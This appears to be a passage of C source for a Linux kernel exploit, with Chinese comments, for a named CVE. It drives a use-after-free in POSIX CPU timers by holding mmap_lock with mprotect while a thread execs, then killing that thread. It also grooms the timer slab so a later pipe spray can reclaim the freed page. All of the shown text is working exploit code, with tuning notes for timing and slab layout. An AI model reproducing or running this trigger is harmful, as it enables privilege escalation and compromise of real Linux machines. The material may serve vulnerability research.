/*
 * CVE-2026-98260 触发层：P(leader) / B(exec 线程) / S(共享 mm 的兄弟进程)
 *
 * 窗口由自己控制，不需要纳秒级竞态：
 *   1. B 建 CLOCK_THREAD_CPUTIME_ID 定时器并 arm（SIGEV_SIGNAL，节点入 task 级 SCHED 树）
 *   2. B execve -> de_thread 完成 exchange_tids（B 的 struct pid 被换给已死的 leader）
 *   3. SIGKILL 打断 exec_mmap 的 mmap_read_lock_killable -> begin_new_exec 失败
 *   4. do_exit -> exit_itimers：pid_task 返回 NULL 不 disarm，k_itimer 被释放但节点留树
 *   5. B 变 zombie 后不 wait4 -> 节点无限期残留 -> spray 抢这页
 *   6. wait4(B) -> release_task -> cleanup_timerqueue -> 对已释放节点 rb_erase
 */

/*
 * S 用 mprotect 占住 mmap_lock 写锁，B 的 exec_mmap 才会在 mmap_read_lock_killable
 * 上停下来。放大器是关 THP：prague 6.12 的 change_pte_range 已经把同一 folio 的连续
 * PTE 一次跳过（没有 mprotect_folio_pte_batch，但 change_huge_pmd 仍然按 pmd 走），
 * 1GB 匿名区被合成 2MB 大页后只剩 512 组，单次 mprotect 缩到几百微秒；
 * madvise(MADV_NOHUGEPAGE) 拆回 4KB 页，每页单独走一遍 pte_modify + 记账。
 *
 * 多放几个 S 一起抢写锁反而更差：它们撞同一把 rwsem 互相阻塞，实际只有一个在跑，
 * 而 1GB VMA 被多个进程反复切会让 TLB shootdown 翻倍。所以这里只起一个。
 */
#define R98260_BIG_SIZE (1024UL << 20)
#define R98260_TIMER_SIGNO (SIGRTMIN + 3)
/* prague: sizeof(k_itimer)=0x100，posix_timers_cache 用 2 页 slab ⇒ 8192/256 = 32 */
#define R98260_TIMER_COUNT 32
#define R98260_MAX_TIMERS 64
#define R98260_S_COUNT 1
#define R98260_S_STACK (128UL << 10)
/*
 * 角色 CPU（逻辑号，物理号 = race_cpu_base + 逻辑号）。
 * P 的 CPU 决定 B 的 do_exit 在哪条 nocb 链上排 call_rcu，也决定回调在哪个
 * rcuoc/N 上执行、页归还到哪个 pcp；S 必须与 P 分核，否则 S 持有写锁时
 * B 根本拿不到 CPU 去走 exec_mmap。
 */
#define R98260_P_CPU 0
#define R98260_S_CPU 1
/* 预填 slab 的空闲 slab 数：SLUB 对 256B 对象取 min_partial=13，留 20 片余量 */
#define R98260_PREFILL_SLABS 20
/*
 * D 态要连续命中几次才算「卡在 mmap_read_lock_killable」。
 * de_thread 的 notify_count 等待、unshare_files、exec_update_lock 都会短暂 D，
 * 但都撑不过 2ms；S 持有 mmap_lock 写锁的窗口是 s_lock_us 量级（40~150ms），
 * 卡在那里的进程全程 D。3 次 × 1ms 足以区分。
 */
#define R98260_BLOCKED_STREAK 3

/* struct r98260_shared / r98260_ctx 定义在文件头部的结构区 */

static struct r98260_ctx r98260_ctx;
static timer_t r98260_timers[R98260_MAX_TIMERS];
static int r98260_timers_made;
/* 最近一次 r98260_launch 是否真的把 B 卡在了 exec_mmap 上（= 这一轮有 UAF） */
static int r98260_last_blocked;

static long long r98260_now_ns(void) {
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000000000LL + ts.tv_nsec;
}

static int r98260_s_entry(void *arg) {
    struct r98260_ctx *ctx = arg;
    struct r98260_shared *shared = ctx->shared;
    unsigned int round = 0;

    pin_cpu(R98260_S_CPU);

    while (!atomic_load_explicit(&shared->s_go, memory_order_acquire))
        sched_yield();

    while (!atomic_load_explicit(&shared->s_stop, memory_order_relaxed)) {
        /*
         * 进锁前先报数：B 要等的是「写锁已持有」，不是「刚放锁」。
         * 报数和 mprotect 之间不能插任何延时 —— B 靠这个数推算进锁时刻，
         * 一旦中间有随机延迟，B 睡醒时 S 可能还没进内核，直接穿过去。
         */
        atomic_fetch_add_explicit(&shared->s_enter, 1, memory_order_seq_cst);
        /*
         * 必须交替翻 RW / R：mprotect_fixup 在 newflags == vma->vm_flags 时
         * 直接返回，只拿写锁不做 change_protection，持锁只剩几十微秒。
         * 每圈都改一次真实权限，才会走完整条 change_protection 遍历。
         * 每个 S 用不同的起始页错开，否则会被上游提前合并成同一个 no-op。
         */
        {
            long long t0 = r98260_now_ns();
            int rc = mprotect(ctx->big_area +
                                  (size_t)((round + (unsigned int)ctx->s_slot) & 3) * 0x1000,
                              ctx->big_size - 0x3000,
                              ((round + (unsigned int)ctx->s_slot) & 1) ? (PROT_READ | PROT_WRITE)
                                                                       : PROT_READ);

            atomic_fetch_add_explicit(&shared->s_lock_ns, r98260_now_ns() - t0,
                                      memory_order_relaxed);
            if (rc != 0) {
                printf("R98260_MPROTECT_FAIL rounds=%d errno=%d\n",
                       atomic_load_explicit(&shared->s_rounds, memory_order_relaxed), errno);
                fflush(stdout);
                break;
            }
        }
        round++;
        atomic_fetch_add_explicit(&shared->s_rounds, 1, memory_order_relaxed);
    }
    return 0;
}

static void *r98260_b_entry(void *arg) {
    struct r98260_ctx *ctx = arg;
    struct r98260_shared *shared = ctx->shared;
    sigset_t block;
    struct sigevent sev;
    struct itimerspec its;
    char *const argv[] = {(char *)"/proc/self/exe", (char *)"--exec-child", NULL};

    /*
     * B 必须与 L 同核。posix_timer_free 的 call_rcu 记在发起它的那个 CPU 上，
     * 而 force_rcu_callbacks 只冲 L 所在那一核；B 自由调度会把回调散到别的核，
     * 冲刷打空，那 32 个对象赖在 slab 里不肯 discard，UAF 页就永远抢不到。
     */
    pin_cpu(R98260_P_CPU);

    atomic_store_explicit(&shared->b_tid, (int)syscall(SYS_gettid), memory_order_release);

    sigemptyset(&block);
    sigaddset(&block, R98260_TIMER_SIGNO);
    pthread_sigmask(SIG_BLOCK, &block, NULL);

    /*
     * 必须 SIGEV_SIGNAL：posix_cpu_timer_set() 里只有非 SIGEV_NONE 才走 arm_timer()，
     * SIGEV_NONE 的 CPU 定时器永远不入树，UAF 前提根本不存在。signo 取一个被 block
     * 住的实时信号，it_value 给 3600s 让它永远不到期。
     */
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_SIGNAL;
    sev.sigev_signo = R98260_TIMER_SIGNO;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_sec = 3600;

    for (int k = 0; k < ctx->timer_count && k < R98260_MAX_TIMERS; k++) {
        timer_t t;

        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t) != 0)
            break;
        if (timer_settime(t, 0, &its, NULL) != 0) {
            timer_delete(t);
            break;
        }
        r98260_timers[r98260_timers_made++] = t;
    }
    atomic_store_explicit(&shared->timer_armed, r98260_timers_made, memory_order_release);

    while (!atomic_load_explicit(&shared->s_go, memory_order_acquire))
        sched_yield();

    /*
     * s_enter 在 mprotect 之前自增。S 从自增到真正拿到写锁要过一次系统调用
     * 入口，B 从睡醒到 exec_mmap 同样要过 bprm_creds_from_file、de_thread
     * 一长串，两者本来就基本同步。中间再插睡眠只会把相位推得不可控 ——
     * violin 上实测睡 0.5~1.7ms 时 blocked 只有 5%，不睡反而更高。
     */
    {
        int r0 = atomic_load_explicit(&shared->s_enter, memory_order_seq_cst);
        long long deadline = r98260_now_ns() + 200000000LL;

        while (atomic_load_explicit(&shared->s_enter, memory_order_seq_cst) == r0 &&
               r98260_now_ns() < deadline)
            ;
    }

    atomic_store_explicit(&shared->exec_entered, 1, memory_order_release);
    atomic_store_explicit(&shared->exec_start_ns, r98260_now_ns(), memory_order_release);

    execv("/proc/self/exe", argv);
    /* 走到这里说明 execv 失败（EXDEV/E2BIG 等），B 没进 exec，节点状态未知 */
    atomic_store_explicit(&shared->exec_failed, 1, memory_order_release);
    return NULL;
}

/*
 * 预填 posix_timers_cache 的 partial list。
 *
 * B 的 32 个 k_itimer 必须独占一整片 order-1 slab，且那片 slab 在 B 的对象
 * 全部释放时要直接 discard 回 buddy —— 否则它留在 partial list 里，下一次
 * timer_create 会把它复用掉，悬空节点指向的就是新分配的对象。
 * SLUB 只在 n->nr_partial >= s->min_partial 时才 discard。本机实测
 * min_partial=5、cpu_partial=52（⇒ cpu_partial_slabs=4）：空 slab 先挂
 * per-CPU partial 链，攒满 4 片才下沉到 node partial，之后才可能 discard。
 * 所以先建一批再全删，让回调把 partial 填满。
 *
 * 必须整批建完再整批删：边建边删会让冲刷发生在中途，剩下的分配又把刚 discard
 * 的页抓回来。
 */
static void r98260_prefill_partial(int slabs) {
    int count = slabs * R98260_TIMER_COUNT;
    int *ids = malloc(sizeof(int) * (size_t)count);
    int made = 0;

    if (!ids)
        die("malloc prefill ids");
    for (int i = 0; i < count; i++) {
        int id = -1;

        if (timer_create_raw(CLOCK_MONOTONIC, &id))
            break;
        ids[made++] = id;
    }
    for (int i = 0; i < made; i++)
        syscall(SYS_timer_delete, ids[i]);
    free(ids);
    printf("R98260_PREFILL slabs=%d created=%d\n", slabs, made);
    fflush(stdout);
}

static void r98260_run_p(void) {
    struct r98260_ctx *ctx = &r98260_ctx;
    struct r98260_shared *shared = ctx->shared;
    pthread_t b_thread;
    int s_made = 0;

    pin_cpu(R98260_P_CPU);
    atomic_store_explicit(&shared->l_tid, (int)syscall(SYS_gettid), memory_order_release);

    /* 必须在 B 建定时器之前：预填的回调排在 B 的前面，冲刷时先腾出 partial */
    r98260_prefill_partial(R98260_PREFILL_SLABS);

    ctx->big_area = mmap(NULL, ctx->big_size, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (ctx->big_area == MAP_FAILED) {
        printf("R98260_MMAP_FAIL errno=%d\n", errno);
        fflush(stdout);
        _exit(103);
    }
    /* 必须逐页触碰：mprotect 的耗时正比于真实存在的 PTE 数量，
       页没分配它就跳过，持锁时间会缩到几十微秒。 */
    for (size_t off = 0; off < ctx->big_size; off += 4096)
        ctx->big_area[off] = 1;

    madvise(ctx->big_area, ctx->big_size, MADV_NOHUGEPAGE);

    /*
     * S 的栈和 ctx 都单独 mmap：big_area 会被 mprotect 翻成只读，栈落在里面
     * 就会在下一圈把自己踩死。
     */
    for (int slot = 0; slot < R98260_S_COUNT; slot++) {
        struct r98260_ctx *sctx;
        void *stack;
        pid_t s_pid;

        sctx = mmap(NULL, sizeof(*sctx), PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1,
                    0);
        stack = mmap(NULL, R98260_S_STACK, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS,
                     -1, 0);
        if (sctx == MAP_FAILED || stack == MAP_FAILED) {
            printf("R98260_S_MMAP_FAIL slot=%d errno=%d\n", slot, errno);
            fflush(stdout);
            break;
        }
        *sctx = *ctx;
        sctx->s_slot = slot;
        /* clone 的栈指针从高地址往低长 */
        s_pid = clone(r98260_s_entry, (char *)stack + R98260_S_STACK,
                      CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SIGHAND | SIGCHLD, sctx);
        if (s_pid < 0) {
            printf("R98260_CLONE_FAIL slot=%d errno=%d\n", slot, errno);
            fflush(stdout);
            break;
        }
        s_made++;
    }
    if (!s_made) {
        printf("R98260_CLONE_FAIL s_made=0\n");
        fflush(stdout);
        _exit(104);
    }
    if (pthread_create(&b_thread, NULL, r98260_b_entry, ctx) != 0) {
        printf("R98260_PTHREAD_FAIL errno=%d\n", errno);
        fflush(stdout);
        _exit(105);
    }

    while (atomic_load_explicit(&shared->timer_armed, memory_order_acquire) <= 0)
        sched_yield();
    atomic_store_explicit(&shared->p_ready, 1, memory_order_release);

    /* leader 必须存活：de_thread 的 zap_other_threads 要亲手杀掉它 */
    for (;;)
        pause();
}

/* 等 /proc/<pid>/task/<tid> 消失 == exchange_tids 已完成 */
static int r98260_wait_tid_gone(pid_t pid, int tid, int timeout_ms) {
    char path[96];
    long long deadline = r98260_now_ns() + (long long)timeout_ms * 1000000LL;

    snprintf(path, sizeof(path), "/proc/%d/task/%d", pid, tid);
    while (r98260_now_ns() < deadline) {
        if (access(path, F_OK) != 0)
            return 1;
        sched_yield();
    }
    return 0;
}

/*
 * 等 B 进入 D 态。
 *
 * 单次采样不够：de_thread 的 while (sig->notify_count) schedule() 是
 * TASK_KILLABLE，也会被读成 D；unshare_files / exec_update_lock 同样。这些点
 * 之后 exec 仍会成功，begin_new_exec 自己在 :1292 调 posix_cpu_timers_exit 把
 * 节点清掉，没有 UAF。只有卡在 exec_mmap 的 mmap_read_lock_killable 上等 S
 * 放锁，才会稳定连续 D —— 所以要求连续 R98260_BLOCKED_STREAK 次采样一致。
 */
static int r98260_proc_state(pid_t pid);

static int r98260_wait_blocked(pid_t pid, int timeout_ms) {
    long long deadline = r98260_now_ns() + (long long)timeout_ms * 1000000LL;
    int streak = 0;

    while (r98260_now_ns() < deadline) {
        if (r98260_proc_state(pid) == 'D') {
            if (++streak >= R98260_BLOCKED_STREAK)
                return 1;
            {
                struct timespec gap = { .tv_nsec = 1000000 };

                nanosleep(&gap, NULL);
            }
            continue;
        }
        streak = 0;
        sched_yield();
    }
    return 0;
}

static int r98260_proc_state(pid_t pid) {
    char path[64], buf[512];
    int fd;
    ssize_t n;
    char *p;

    snprintf(path, sizeof(path), "/proc/%d/stat", pid);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = '\0';
    p = strrchr(buf, ')');
    if (!p || p[1] != ' ')
        return -1;
    return (unsigned char)p[2];
}

static int r98260_wait_zombie(pid_t pid, int timeout_ms) {
    long long deadline = r98260_now_ns() + (long long)timeout_ms * 1000000LL;

    while (r98260_now_ns() < deadline) {
        if (r98260_proc_state(pid) == 'Z')
            return 1;
        sched_yield();
    }
    return 0;
}

/*
 * 起一轮 P/B/S，把 B 推到 zombie（timer 节点已悬空）后返回 B 的 pid。
 * 失败返回 -1。调用者负责在 spray 之后 waitpid() 触发 cleanup_timerqueue。
 *
 * slab 布局：B 的 k_itimer 必须独占整页，页才会在释放后归还 buddy，pipe spray
 * 才有机会抢到它。先手建一批再删掉，把 cache 现有空闲槽吃干净，逼 B 从新开的
 * slab 分配，B 一死整页就空。
 */
static pid_t r98260_launch(int timer_count, int timeout_ms) {
    struct r98260_ctx *ctx = &r98260_ctx;
    struct r98260_shared *shared;
    pid_t pid;
    int b_tid;

    memset(ctx, 0, sizeof(*ctx));
    shared = mmap(NULL, sizeof(*shared), PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1,
                  0);
    if (shared == MAP_FAILED)
        return -1;
    memset(shared, 0, sizeof(*shared));
    ctx->shared = shared;
    ctx->big_size = R98260_BIG_SIZE;
    ctx->timer_count = timer_count;
    r98260_timers_made = 0;

    pid = fork();
    if (pid < 0) {
        munmap(shared, sizeof(*shared));
        return -1;
    }
    if (pid == 0)
        r98260_run_p();

    while (!atomic_load_explicit(&shared->p_ready, memory_order_acquire)) {
        if (r98260_proc_state(pid) == 'Z') {
            munmap(shared, sizeof(*shared));
            return -1;
        }
        sched_yield();
    }

    atomic_store_explicit(&shared->s_go, 1, memory_order_release);
    b_tid = atomic_load_explicit(&shared->b_tid, memory_order_acquire);

    if (!r98260_wait_tid_gone(pid, b_tid, 2000)) {
        printf("R98260_EXCH_TIMEOUT pid=%d tid=%d\n", pid, b_tid);
        fflush(stdout);
        kill(pid, SIGKILL);
        terminate_and_reap(pid, NULL);
        munmap(shared, sizeof(*shared));
        return -1;
    }

    {
        /*
         * tid 消失只说明 exchange_tids 走完。此后 B 要么在 exec_mmap 的
         * mmap_read_lock_killable 上被 S 挡住，要么已经冲过去成功 exec ——
         * 后者 begin_new_exec 会在 :1292 自己调 posix_cpu_timers_exit 把节点
         * 清干净，没有 UAF。区分两者靠三条：
         *
         * 1. 连续 D 采样（R98260_BLOCKED_STREAK）：短睡眠点撑不住。
         * 2. exec_entered：B 已走到 execv，说明 exec 至少开始了；此时再看
         *    它是否还活着且仍 D —— 活着又 D 就是被挡住了。
         * 3. exec_failed：execv 返回过，B 根本没进出 exec 语义，本轮作废。
         */
        int blocked = r98260_wait_blocked(pid, 50);
        int entered = atomic_load_explicit(&shared->exec_entered, memory_order_acquire);
        int failed = atomic_load_explicit(&shared->exec_failed, memory_order_acquire);
        char st = r98260_proc_state(pid);

        /* exec 已成功（进程还活着说明没被 exit_group 带走，或已换成新镜像）
         * 时节点一定被内核清过，本轮不含 UAF。failed 同理。 */
        if (failed || (entered && st != 'D')) {
            printf("R98260_GATE pid=%d blocked=0 state=%c entered=%d failed=%d "
                   "s_rounds=%d s_lock_us=%lld reason=%s\n",
                   pid, st, entered, failed,
                   atomic_load_explicit(&shared->s_rounds, memory_order_relaxed),
                   (long long)(atomic_load_explicit(&shared->s_lock_ns, memory_order_relaxed) /
                               1000),
                   failed ? "exec_failed" : "exec_passed");
            fflush(stdout);
            atomic_store_explicit(&shared->s_stop, 1, memory_order_release);
            terminate_and_reap(pid, NULL);
            munmap(shared, sizeof(*shared));
            r98260_last_blocked = 0;
            return -1;
        }

        printf("R98260_GATE pid=%d blocked=%d state=%c entered=%d failed=%d "
               "s_rounds=%d s_lock_us=%lld\n",
               pid, blocked, st, entered, failed,
               atomic_load_explicit(&shared->s_rounds, memory_order_relaxed),
               (long long)(atomic_load_explicit(&shared->s_lock_ns, memory_order_relaxed) / 1000));
        fflush(stdout);
        atomic_store_explicit(&shared->s_stop, 1, memory_order_release);
        if (!blocked) {
            terminate_and_reap(pid, NULL);
            munmap(shared, sizeof(*shared));
            r98260_last_blocked = 0;
            return -1;
        }
        r98260_last_blocked = 1;
    }

    kill(pid, SIGKILL);

    if (!r98260_wait_zombie(pid, timeout_ms)) {
        printf("R98260_ZOMBIE_TIMEOUT pid=%d\n", pid);
        fflush(stdout);
        kill(pid, SIGKILL);
        terminate_and_reap(pid, NULL);
        munmap(shared, sizeof(*shared));
        return -1;
    }

    /* 让 S 停下并退出，避免继续抢 mmap_lock 干扰后续 spray */
    atomic_store_explicit(&shared->s_stop, 1, memory_order_release);

    return pid;
}
